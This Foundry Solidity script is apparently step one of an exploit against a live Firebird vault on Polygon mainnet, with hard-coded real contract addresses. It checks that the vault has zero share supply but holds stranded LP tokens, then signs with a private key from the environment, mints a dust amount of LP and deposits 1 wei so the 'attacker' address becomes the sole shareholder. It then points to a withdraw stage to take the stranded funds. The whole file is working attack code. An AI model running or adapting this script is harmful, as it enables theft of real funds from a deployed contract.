// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/FirebirdInterfaces.sol";

/// @notice EX-74 Firebird empty-supply Vault capture — step 1 (EOA transactions).
/// @dev Chain id 137 (Polygon). Reads PRIVATE_KEY from env only. Never run with
///      --broadcast unless CONFIRM_BROADCAST=YES_EX74 is set in the wrapper.
///      EX74_PREFLIGHT_ONLY=1 performs read-only live checks without a key.
contract DepositScript is Script {
    address constant VAULT = 0x1d96B742F93CB0038ECb7Aa9643807CF2657Ce7e;
    address constant CATLP = 0x8432E5C41C5c9Fd2A4c0c7deF017eFB4F89c1327;
    address constant DAI   = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant USDT  = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;

    function run() external {
        require(block.chainid == 137, "EX74 ABORT: chain-id must be 137 (Polygon)");
        IFirebirdVault vault = IFirebirdVault(VAULT);
        IUniV2Pair pair = IUniV2Pair(CATLP);

        // Preflight: abort if the empty-supply first-depositor condition or fees changed.
        require(vault.token() == CATLP, "EX74 ABORT: vault token changed");
        require(vault.totalSupply() == 0, "EX74 ABORT: vault totalSupply != 0");
        require(vault.balance() > 0, "EX74 ABORT: no stranded LP balance");
        require(!vault.depositPaused(), "EX74 ABORT: deposit paused");
        require(!vault.withdrawPaused(), "EX74 ABORT: withdraw paused");
        require(vault.controller() == 0x62c1B18902674AbEbB0B354dd4b3A511A73f97f0, "EX74 ABORT: controller changed");
        require(IVaultControllerMin(vault.controller()).withdrawalFee() == 0, "EX74 ABORT: controller fee");
        require(IVaultMasterMin(vault.getVaultMaster()).withdrawalProtectionFee() == 0, "EX74 ABORT: protection fee");
        require(pair.token0() == DAI && pair.token1() == USDT, "EX74 ABORT: pair tokens changed");
        (uint112 r0, uint112 r1, ) = pair.getReserves();
        require(r0 > 0 && r1 > 0, "EX74 ABORT: empty reserves");

        console2.log("chainid", block.chainid);
        console2.log("block", block.number);
        console2.log("vault totalSupply", vault.totalSupply());
        console2.log("vault balance LP wei", vault.balance());
        console2.log("pair reserve DAI wei", uint256(r0));
        console2.log("pair reserve USDT0 units", uint256(r1));

        bool preflightOnly = vm.envOr("EX74_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("EX74_PREFLIGHT", "OK_NO_KEY_READ_ONLY");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(IERC20Min(DAI).balanceOf(attacker) >= 1e12, "EX74 ABORT: attacker DAI < 0.000001 DAI");
        require(IERC20Min(USDT).balanceOf(attacker) >= 1000, "EX74 ABORT: attacker USDT0 < 0.001");

        vm.startBroadcast(pk);
        // Acquire tiny CAT-LP permissionlessly (1e-6 DAI + 0.001 USDT0).
        require(IERC20Min(DAI).transfer(CATLP, 1e12), "DAI transfer failed");
        require(IERC20Min(USDT).transfer(CATLP, 1000), "USDT0 transfer failed");
        uint256 minted = pair.mint(attacker);
        require(minted > 0, "no LP minted");
        // Deposit 1 wei LP; totalSupply()==0 => shares = amount = 1 wei.
        require(IERC20Min(CATLP).approve(VAULT, 1), "approve failed");
        uint256 shares = vault.deposit(1, 0);
        require(shares == 1, "EX74 ABORT: did not receive 1 share");
        require(vault.totalSupply() == 1, "EX74 ABORT: supply != 1");
        require(vault.balanceOf(attacker) == 1, "EX74 ABORT: share balance != 1");
        vm.stopBroadcast();

        console2.log("minted LP wei", minted);
        console2.log("vault shares", shares);
        console2.log("EX74_NEXT", "wait 1 block then run stage withdraw");
    }
}
